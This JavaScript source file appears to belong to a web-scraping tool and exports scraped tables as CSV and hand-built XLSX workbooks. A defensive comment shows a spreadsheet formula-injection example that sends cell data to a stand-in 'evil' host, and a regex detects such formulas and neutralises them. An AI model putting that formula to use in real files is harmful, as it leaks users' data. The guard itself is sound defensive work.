/*
 * Magic Scraper - exporters
 *
 * Self-contained CSV and XLSX generators (no external libraries). The XLSX
 * writer builds a minimal, valid Office Open XML workbook packed into a
 * store-only (uncompressed) ZIP, which Excel, LibreOffice and Google Sheets
 * all open. Exposed as window.MDSExport.
 */
(function () {
  'use strict';

  /* ---------- CSV ----------
   *
   * Everything this tool exports came off a page someone else controls, and a
   * cell that begins "=" is run as a formula the moment the file is opened in
   * Excel, LibreOffice or Google Sheets. =HYPERLINK("https://evil/?"&A1,...)
   * sends the row next to it somewhere on a click; Sheets' IMAGE() and
   * IMPORTXML() need no click at all. A leading apostrophe is the usual
   * defence: the spreadsheet reads the rest as text and hides the mark.
   *
   * XLSX needs none of this -- every cell there is written t="inlineStr", and
   * a string cell is never evaluated. JSON is inert. This is a CSV problem and
   * a clipboard problem, so it is fixed in the two places that have it.
   *
   * The exemption matters as much as the rule: -35%, -12.5, +8% and
   * +44 20 7123 4567 are values people are scraping on purpose, and prefixing
   * those would corrupt the data to prevent nothing. Only a leading + or -
   * followed by something that is not a plain number is treated as a formula.
   */
  var FORMULA = /^[\s\u0000-\u001F]*(?:[=@]|[+\-](?![\d.,\s%$\u00a3\u20ac\u00a5]*$))/;
  var guarded = 0;

  function guardCell(v) {
    if (typeof v !== 'string' || !FORMULA.test(v)) return v;
    guarded++;
    return "'" + v;
  }

  function csvCell(v) {
    v = v == null ? '' : String(v);
    v = guardCell(v);
    if (/[",\n\r]/.test(v)) v = '"' + v.replace(/"/g, '""') + '"';
    return v;
  }

  function toCSV(columns, rows) {
    guarded = 0;
    var lines = [columns.map(csvCell).join(',')];
    for (var i = 0; i < rows.length; i++) {
      var r = rows[i];
      lines.push(columns.map(function (c) { return csvCell(r[c]); }).join(','));
    }
    // BOM so Excel reads UTF-8 correctly
    return '﻿' + lines.join('\r\n');
  }

  /* ---------- ZIP (store only) ---------- */

  var CRC_TABLE = (function () {
    var t = new Uint32Array(256);
    for (var n = 0; n < 256; n++) {
      var c = n;
      for (var k = 0; k < 8; k++) c = (c & 1) ? (0xEDB88320 ^ (c >>> 1)) : (c >>> 1);
      t[n] = c >>> 0;
    }
    return t;
  })();

  function crc32(bytes) {
    var c = 0xFFFFFFFF;
    for (var i = 0; i < bytes.length; i++) {
      c = CRC_TABLE[(c ^ bytes[i]) & 0xFF] ^ (c >>> 8);
    }
    return (c ^ 0xFFFFFFFF) >>> 0;
  }

  function strBytes(s) {
    return new TextEncoder().encode(s);
  }

  // The worksheet is built as thousands of small pieces. Joining them into one
  // string first is what used to cap the export: V8 refuses a string over about
  // 512MB with "Invalid string length", which a sheet of roughly 900,000 rows
  // reaches. Encoding piece by piece has no such ceiling -- a Uint8Array that
  // size is fine -- so only memory binds.
  function partsBytes(parts) {
    var enc = new TextEncoder();
    var bufs = [], total = 0;
    for (var i = 0; i < parts.length; i++) {
      var b = enc.encode(parts[i]);
      bufs.push(b); total += b.length;
    }
    var out = new Uint8Array(total), pos = 0;
    for (var j = 0; j < bufs.length; j++) { out.set(bufs[j], pos); pos += bufs[j].length; }
    return out;
  }

  function u16(n) { return [n & 0xFF, (n >>> 8) & 0xFF]; }
  function u32(n) { return [n & 0xFF, (n >>> 8) & 0xFF, (n >>> 16) & 0xFF, (n >>> 24) & 0xFF]; }

  function zipStore(files) {
    // files: [{name, data(Uint8Array)}]
    var chunks = [];
    var central = [];
    var offset = 0;

    files.forEach(function (f) {
      var nameBytes = strBytes(f.name);
      var crc = crc32(f.data);
      var size = f.data.length;

      var local = [].concat(
        u32(0x04034b50), u16(20), u16(0), u16(0), u16(0), u16(0),
        u32(crc), u32(size), u32(size),
        u16(nameBytes.length), u16(0)
      );
      var localHeader = new Uint8Array(local);
      chunks.push(localHeader, nameBytes, f.data);

      var cen = [].concat(
        u32(0x02014b50), u16(20), u16(20), u16(0), u16(0), u16(0), u16(0),
        u32(crc), u32(size), u32(size),
        u16(nameBytes.length), u16(0), u16(0), u16(0), u16(0), u32(0),
        u32(offset)
      );
      central.push(new Uint8Array(cen), nameBytes);

      offset += localHeader.length + nameBytes.length + f.data.length;
    });

    var centralStart = offset;
    var centralSize = 0;
    central.forEach(function (c) { centralSize += c.length; });

    var end = new Uint8Array([].concat(
      u32(0x06054b50), u16(0), u16(0),
      u16(files.length), u16(files.length),
      u32(centralSize), u32(centralStart), u16(0)
    ));

    var all = chunks.concat(central, [end]);
    var total = 0;
    all.forEach(function (a) { total += a.length; });
    var out = new Uint8Array(total);
    var pos = 0;
    all.forEach(function (a) { out.set(a, pos); pos += a.length; });
    return out;
  }

  /* ---------- XLSX ---------- */

  function xmlEsc(s) {
    return String(s == null ? '' : s)
      .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;').replace(/'/g, '&apos;')
      // strip characters illegal in XML 1.0
      .replace(/[\x00-\x08\x0B\x0C\x0E-\x1F]/g, '');
  }

  function colName(n) {
    var s = '';
    n = n + 1;
    while (n > 0) {
      var m = (n - 1) % 26;
      s = String.fromCharCode(65 + m) + s;
      n = Math.floor((n - 1) / 26);
    }
    return s;
  }

  function isNumeric(v) {
    if (typeof v !== 'string' || !/^-?(?:\d+|\d{1,3}(?:,\d{3})+)(?:\.\d+)?$/.test(v)) return false;
    return plainNumber(v.replace(/,/g, ''));
  }

  // IDs are often digit strings. Excel numeric cells discard leading zeros
  // and only retain 15 significant digits; keep those values as text.
  function plainNumber(plain) {
    if (/^-?0\d/.test(plain)) return false;
    var digits = plain.replace(/[^\d]/g, '').replace(/^0+/, '');
    return digits.length <= 15 && Number.isFinite(Number(plain));
  }

  // How a column writes its numbers. Most of Europe groups thousands with a
  // dot and writes decimals after a comma, so a German shop's "1.234" is one
  // thousand two hundred and thirty-four, and it went into the sheet as
  // 1.234. A column is read that way when it shows the signs of it -- two dot
  // groups, a comma before one, two or four-plus digits, or both separators
  // in that order -- and none of the English ones. "1.234" alone could be
  // either, so a column of nothing else keeps it as text: never wrong, only
  // not summable.
  var EN_SIGN = /^-?(?:\d{1,3}(?:,\d{3})+\.\d+|\d+\.(?:\d{1,2}|\d{4,})|\d{4,}\.\d+|\d{1,3}(?:,\d{3}){2,})$/;
  var EU_SIGN = /^-?(?:\d{1,3}(?:\.\d{3})+,\d+|\d+,(?:\d{1,2}|\d{4,})|\d{4,},\d+|\d{1,3}(?:\.\d{3}){2,})$/;
  var EU_NUMBER = /^-?(?:\d+|\d{1,3}(?:\.\d{3})+)(?:,\d+)?$/;
  var DOT_THOUSAND = /^-?\d{1,3}\.\d{3}$/;
  // French writes 1 234,56, the thousands apart by a space (often a
  // non-breaking one). But "912 345 678" is a Spanish phone number, and
  // read as one number it lost its spaces in the sheet. So spaces are taken
  // out only from a value with decimals, or in a column that shows, in its
  // other values, how its numbers are written.
  var SPACE_GROUPS = /^-?\d{1,3}(?:[ \u00a0\u202f]\d{3})+(?:[.,]\d+)?$/;
  function unspaced(v) {
    return typeof v === 'string' && SPACE_GROUPS.test(v) ? v.replace(/[ \u00a0\u202f]/g, '') : v;
  }
  // A column named for phone numbers is text, however its values are
  // grouped. "912.345.678" beside "912 345 678" reads as a European number
  // column, and both became 912345678 in the sheet.
  // Whole words, so "Smartphone price", "Headphones", "Automobile price" and
  // "Cell count" keep their numbers.
  var PHONE_COLUMN = /\b(?:tele)?phones?\b|\btel\b|t[eé]l[eé]?f|t[eé]l[eé]phone|\bfax\b|\b(?:mobile|cell)\b(?!\s*(?:app|price|count|voltage|size|cost)\b)|m[oó]vil|whatsapp|\bhandy\b|電話|携帯|전화|电话|手机/i;
  function numberStyle(rows, col) {
    if (PHONE_COLUMN.test(String(col).replace(/^detail\d*:/, ''))) return 'text';
    var en = false, eu = false;
    for (var i = 0; i < rows.length && !(en && eu); i++) {
      var v = unspaced(bare(rows[i][col]));
      if (typeof v !== 'string') continue;
      if (EN_SIGN.test(v)) en = true;
      if (EU_SIGN.test(v)) eu = true;
    }
    return eu && !en ? 'eu' : en && !eu ? 'en' : eu ? 'mixed' : 'unknown';
  }

  // A price: one number with one currency mark before or after it, and
  // nothing else. "12,50 €" went into the sheet as text, mark and all, so a
  // price column could not be added up -- and with the decimals after a comma,
  // taking the mark out by hand in Excel still left text. The number is
  // written as a number and the mark moves into the cell's format, so the
  // cell reads as the page did and sums.
  // "from €12", "€12/month" and "$10 - $20" are not one price and stay text.
  var MARK = '(?:[A-Z]{1,3})?[$\u20ac\u00a3\u00a5\u20b9\u20a9\u20bd\u20ba\u20aa\u20ab\u0e3f\u20b1\u20b4\u20a6\u20b8\u20bc\u20be]' +
    '|(?:EUR|USD|GBP|CHF|JPY|CNY|CAD|AUD|NZD|SEK|NOK|DKK|PLN|CZK|HUF|RON|BGN|TRY|INR|HKD|SGD|KRW|BRL|MXN|ZAR|AED|SAR|ILS|THB|PHP|IDR|MYR|VND)(?![A-Za-z])' +
    '|z\u0142|K\u010d|kr\\.?';
  var DIGITS = '\\d(?:[\\d., \u00a0\u202f]*\\d)?';
  var MARK_FIRST = new RegExp('^([-\u2212]?)(' + MARK + ')([ \u00a0\u202f]?)([-\u2212]?)(' + DIGITS + ')$');
  var MARK_LAST = new RegExp('^([-\u2212]?)(' + DIGITS + ')([ \u00a0\u202f]?)(' + MARK + ')$');
  function moneyOf(v) {
    if (typeof v !== 'string' || v.length > 40) return null;
    var t = v.trim(), m = MARK_FIRST.exec(t);
    if (m) return { num: (m[1] || m[4] ? '-' : '') + m[5], mark: m[2], first: true, gap: !!m[3] };
    m = MARK_LAST.exec(t);
    if (m) return { num: (m[1] ? '-' : '') + m[2], mark: m[4], first: false, gap: !!m[3] };
    return null;
  }
  // What a column's style and numbers are read from: the value with its mark off.
  function bare(v) {
    var m = moneyOf(v);
    return m ? m.num : v;
  }
  // The cell format that shows a price as the page wrote it: the mark on its
  // own side, a space where there was one, as many decimals as it had. The
  // separators are Excel's to choose, by the reader's own settings.
  function moneyFormat(m, plain) {
    var places = plain.indexOf('.') < 0 ? 0 : plain.length - plain.indexOf('.') - 1;
    var digits = '#,##0' + (places ? '.' + new Array(places + 1).join('0') : '');
    return m.first ? '"' + m.mark + (m.gap ? ' ' : '') + '"' + digits : digits + '"' + (m.gap ? ' ' : '') + m.mark + '"';
  }

  // The number to write for a value, or null to keep it as text.
  function numberFor(v, style) {
    if (typeof v !== 'string' || style === 'text') return null;
    if (SPACE_GROUPS.test(v) && !/[.,]\d+$/.test(v) && style !== 'eu' && style !== 'en') return null;
    v = unspaced(v);
    if (style === 'eu') {
      if (!EU_NUMBER.test(v)) return null;
      var plain = v.replace(/\./g, '').replace(',', '.');
      return plainNumber(plain) ? plain : null;
    }
    if (style === 'unknown' && DOT_THOUSAND.test(v)) return null;
    return isNumeric(v) ? v.replace(/,/g, '') : null;
  }

  // `formats` collects the price formats the sheet uses, in order: a cell's
  // s="n" is the n-th of them (0 is the plain cell every other one is).
  function sheetXML(columns, rows, formats) {
    var out = [];
    out.push('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>');
    out.push('<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">');
    var colsAt = out.length, wide = [];          // where <cols> goes: before <sheetData>
    out.push('<sheetData>');

    // header row
    out.push('<row r="1">');
    for (var c = 0; c < columns.length; c++) {
      out.push('<c r="' + colName(c) + '1" t="inlineStr"><is><t xml:space="preserve">' +
        xmlEsc(columns[c]) + '</t></is></c>');
    }
    out.push('</row>');

    var styles = columns.map(function (col) { return numberStyle(rows, col); });
    for (var i = 0; i < rows.length; i++) {
      var rowNum = i + 2;
      out.push('<row r="' + rowNum + '">');
      for (var j = 0; j < columns.length; j++) {
        var val = rows[i][columns[j]];
        if (val == null || val === '') continue;
        var ref = colName(j) + rowNum;
        var num = numberFor(val, styles[j]);
        var money = num == null && formats ? moneyOf(val) : null;
        var price = money ? numberFor(money.num, styles[j]) : null;
        if (num != null) {
          out.push('<c r="' + ref + '"><v>' + num + '</v></c>');
        } else if (price != null) {
          var fmt = moneyFormat(money, price), at = formats.indexOf(fmt);
          if (at < 0) at = formats.push(fmt) - 1;
          out.push('<c r="' + ref + '" s="' + (at + 1) + '"><v>' + price + '</v></c>');
          wide[j] = Math.max(wide[j] || 0, String(val).length);
        } else {
          out.push('<c r="' + ref + '" t="inlineStr"><is><t xml:space="preserve">' +
            xmlEsc(val) + '</t></is></c>');
        }
      }
      out.push('</row>');
    }

    // A number too long for its column shows as ##### until the column is
    // dragged wider, where text simply runs on. So a column of prices is as
    // wide as its longest one.
    var cols = '';
    for (var w = 0; w < wide.length; w++) {
      if (wide[w]) cols += '<col min="' + (w + 1) + '" max="' + (w + 1) + '" width="' + Math.min(40, Math.max(10, wide[w] + 3)) + '" customWidth="1"/>';
    }
    if (cols) out.splice(colsAt, 0, '<cols>' + cols + '</cols>');

    out.push('</sheetData></worksheet>');
    return out;                      // pieces, not one string -- see partsBytes
  }

  // The sheet limit is the file format's, not this writer's: a .xlsx worksheet
  // holds 1,048,576 rows including the header. Past that, Excel refuses the
  // file it was handed, so say so here instead.
  var XLSX_MAX_ROWS = 1048576;

  // The styles part, written only for a sheet that has prices in it: one cell
  // format per price format, after the plain one. Everything else in it is
  // the least a workbook with a styles part has to carry.
  function stylesXML(formats) {
    var fmts = '', xfs = '<xf numFmtId="0" fontId="0" fillId="0" borderId="0" xfId="0"/>';
    formats.forEach(function (f, i) {
      fmts += '<numFmt numFmtId="' + (164 + i) + '" formatCode="' + xmlEsc(f) + '"/>';
      xfs += '<xf numFmtId="' + (164 + i) + '" fontId="0" fillId="0" borderId="0" xfId="0" applyNumberFormat="1"/>';
    });
    return '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
      '<styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">' +
      '<numFmts count="' + formats.length + '">' + fmts + '</numFmts>' +
      '<fonts count="1"><font><sz val="11"/><name val="Calibri"/><family val="2"/></font></fonts>' +
      '<fills count="2"><fill><patternFill patternType="none"/></fill><fill><patternFill patternType="gray125"/></fill></fills>' +
      '<borders count="1"><border><left/><right/><top/><bottom/><diagonal/></border></borders>' +
      '<cellStyleXfs count="1"><xf numFmtId="0" fontId="0" fillId="0" borderId="0"/></cellStyleXfs>' +
      '<cellXfs count="' + (formats.length + 1) + '">' + xfs + '</cellXfs>' +
      '<cellStyles count="1"><cellStyle name="Normal" xfId="0" builtinId="0"/></cellStyles>' +
      '</styleSheet>';
  }

  function toXLSX(columns, rows) {
    if (rows.length + 1 > XLSX_MAX_ROWS) {
      throw new Error('A .xlsx sheet holds ' + (XLSX_MAX_ROWS - 1).toLocaleString() +
        ' rows and this run has ' + rows.length.toLocaleString() + '. Export CSV instead.');
    }
    var formats = [];
    var sheet = partsBytes(sheetXML(columns, rows, formats));
    var styled = formats.length > 0;
    var files = [
      { name: '[Content_Types].xml', data: strBytes(
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
        '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>' +
        '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
        (styled ? '<Override PartName="/xl/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml"/>' : '') +
        '</Types>') },
      { name: '_rels/.rels', data: strBytes(
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
        '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>' +
        '</Relationships>') },
      { name: 'xl/workbook.xml', data: strBytes(
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
        '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" ' +
        'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">' +
        '<sheets><sheet name="Data" sheetId="1" r:id="rId1"/></sheets></workbook>') },
      { name: 'xl/_rels/workbook.xml.rels', data: strBytes(
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>' +
        '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>' +
        (styled ? '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>' : '') +
        '</Relationships>') },
      { name: 'xl/worksheets/sheet1.xml', data: sheet }
    ];
    if (styled) files.push({ name: 'xl/styles.xml', data: strBytes(stylesXML(formats)) });
    return zipStore(files);
  }

  const target = typeof window === "undefined" ? globalThis : window;
  target.MDSExport = {
    toCSV: toCSV,
    toXLSX: toXLSX,
    // The comparison reads a price the way the sheet wrote it.
    moneyOf: moneyOf,
    XLSX_MAX_ROWS: XLSX_MAX_ROWS,
    // The clipboard lands in the same programs a CSV does, so the copy path
    // uses the same guard; resetGuard/guardCount let it report the tally the
    // way toCSV does.
    guardCell: guardCell,
    // lib/importfile.js takes the apostrophe back off what this guarded, so
    // the two must agree on what a formula looks like.
    FORMULA: FORMULA,
    resetGuard: function () { guarded = 0; },
    guardCount: function () { return guarded; }
  };
})();
